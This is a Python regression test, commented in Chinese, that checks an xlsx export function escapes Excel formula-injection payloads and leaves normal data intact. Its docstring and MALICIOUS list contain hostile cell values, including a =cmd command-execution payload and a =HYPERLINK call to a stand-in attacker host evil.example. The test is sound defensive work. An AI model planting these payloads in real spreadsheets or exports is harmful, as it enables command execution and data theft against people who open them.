# -*- coding: utf-8 -*-
"""Excel 公式注入（CSV Injection）防护回归测试（2026-11-20，S-1）

背景缺陷：
  lease 的 `excel_utils.build_xlsx` 直接 `ws.append(list(row))` 写单元格，
  **全文没有任何净化**（water 侧有 `core/helpers.py:_sanitize_workbook`，两侧不对称）。
  导出的 xlsx 含用户可控列（合同号 / 承租方 / 承租人 / 备注 / 身份证号 /
  联系电话 / 房屋位置 等）。若单元格文本以 `=` `+` `-` `@` TAB 开头，
  Excel 打开时会把它当**公式**执行：
      =cmd|'/c calc'!A1                  → 本机执行命令
      =HYPERLINK("http://evil/x","点我") → 打开时外带数据
  攻击者只需创建一个合同并让管理员点「导出 Excel」即可触发。

本用例锁定：
  1) 危险首字符的字符串单元格在导出后必须带前导单引号（成为纯文本）；
  2) 正常文本**不得**被误伤（不能给所有单元格都加引号 —— 那会污染数据）；
  3) 金额列仍须是**数值**类型 + `#,##0.00` 格式（净化不能破坏数字格式）；
  4) **所有导出端点都必须走 build_xlsx** —— 新增导出路径若绕过它，本用例会红。
"""
import io
import os
import re
import sys

BASE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, BASE)

import excel_utils  # noqa: E402
from openpyxl import load_workbook  # noqa: E402

FAILED = []
COUNT = [0]


def check(name, cond, extra=""):
    COUNT[0] += 1
    if cond:
        print(f"  ✓ {name}")
    else:
        FAILED.append(name)
        print(f"  ✗ {name} {extra}")


# 恶意与正常样本：必须能被 Excel 触发公式的写法都在内
MALICIOUS = [
    "=cmd|'/c calc'!A1",
    '=HYPERLINK("http://evil.example/x","点我")',
    "=1+1",
    "+1+1",
    "-2+3",
    "@SUM(A1:A9)",
    "\t=1+1",          # 前导 TAB
]
NORMAL = [
    "合同HT2026001",
    "邵阳市综合贸易总公司",
    "正常备注内容",
    "13800138000",
    "2026-01-01",
]

TRIGGERS = ("=", "+", "-", "@", "\t", "\r")


def _export_and_read(headers, rows, money_cols=None):
    data = excel_utils.build_xlsx(headers, rows, "注入测试", money_cols=money_cols)
    wb = load_workbook(io.BytesIO(data))
    return wb.active


print("=" * 70)
print("Excel 公式注入防护回归（S-1）")
print("=" * 70)

# ---- 1) 恶意样本必须全部被转义 ----
headers = ["合同号", "承租方", "备注"]
rows = [[m, m, "备注"] for m in MALICIOUS]
ws = _export_and_read(headers, rows)

danger_left = []
for r in ws.iter_rows(min_row=2):
    for c in r:
        v = c.value
        if isinstance(v, str) and v[:1] in TRIGGERS:
            danger_left.append((c.coordinate, v))
check("恶意样本全部被转义（无残留公式单元格）",
      not danger_left, f"残留: {danger_left[:3]}")

# 转义后应保留原文内容（只多一个前导单引号）
first = ws.cell(row=2, column=1).value
check("转义后仍保留原始文本内容",
      isinstance(first, str) and first.endswith(MALICIOUS[0]) and first.startswith("'"),
      f"实际: {first!r}")

# ---- 2) 正常样本不得被误伤 ----
rows2 = [[n] for n in NORMAL]
ws2 = _export_and_read(["正常列"], rows2)
mangled = [ws2.cell(row=i + 2, column=1).value for i in range(len(NORMAL))
           if ws2.cell(row=i + 2, column=1).value != NORMAL[i]]
check("正常文本未被误伤（未加多余引号）", not mangled, f"被改动: {mangled[:3]}")

# ---- 3) 金额列仍是数值 + 数字格式 ----
ws3 = _export_and_read(["合同号", "金额"], [["HT1", 1234.56]], money_cols=[1])
amt = ws3.cell(row=2, column=2)
check("金额列仍为数值类型",
      isinstance(amt.value, (int, float)) and not isinstance(amt.value, bool),
      f"实际类型: {type(amt.value).__name__}")
check("金额列数字格式仍为 #,##0.00",
      amt.number_format == "#,##0.00", f"实际: {amt.number_format}")

# ---- 4) 所有导出端点都必须走 build_xlsx（防新增路径绕过）----
main_src = open(os.path.join(BASE, "main.py"), encoding="utf-8").read()
bypass = []
for m in re.finditer(r"Workbook\(\)|\.save\(", main_src):
    bypass.append(m.group(0))
check("main.py 里没有绕过 build_xlsx 的直接 xlsx 生成",
      not bypass, f"发现: {bypass[:3]}")

# 导出接口清单：**xlsx 类**端点都应调用 build_xlsx
# （pdf 端点走 build_pdf，不在 Excel 公式注入的防护范围内 —— PDF 侧有 R-01 的
#   XML 转义防护，见 excel_utils._pdf_text）
export_endpoints = re.findall(
    r'@app\.get\("(/api/[^"]*export[^"]*)"\)(.*?)(?=@app\.|def main|\Z)',
    main_src, re.S)
xlsx_endpoints = [(p, body) for p, body in export_endpoints
                  if p.endswith(("/excel", "/xlsx"))]
no_build = [p for p, body in xlsx_endpoints if "build_xlsx" not in body]
check("全部 xlsx 导出端点均经由 build_xlsx（含防护）",
      not no_build and len(xlsx_endpoints) >= 4,
      f"xlsx 端点 {len(xlsx_endpoints)} 个，未走 build_xlsx 的: {no_build}")

# ---- 5) 净化函数本身的边界 ----
check("_sanitize_cell_value 不改动数字",
      excel_utils._sanitize_cell_value(123.45) == 123.45)
check("_sanitize_cell_value 不改动 None",
      excel_utils._sanitize_cell_value(None) is None)
check("_sanitize_cell_value 不改动普通字符串",
      excel_utils._sanitize_cell_value("普通文本") == "普通文本")
check("_sanitize_cell_value 对已带引号的不重复加引号",
      excel_utils._sanitize_cell_value("'=1+1") == "'=1+1")

# ---- 汇总 ----
print("-" * 70)
print(f"结果: {COUNT[0] - len(FAILED)}/{COUNT[0]} 通过")
if FAILED:
    print("失败项:")
    for f in FAILED:
        print("  -", f)
    sys.exit(1)
print("全部通过 🎉")
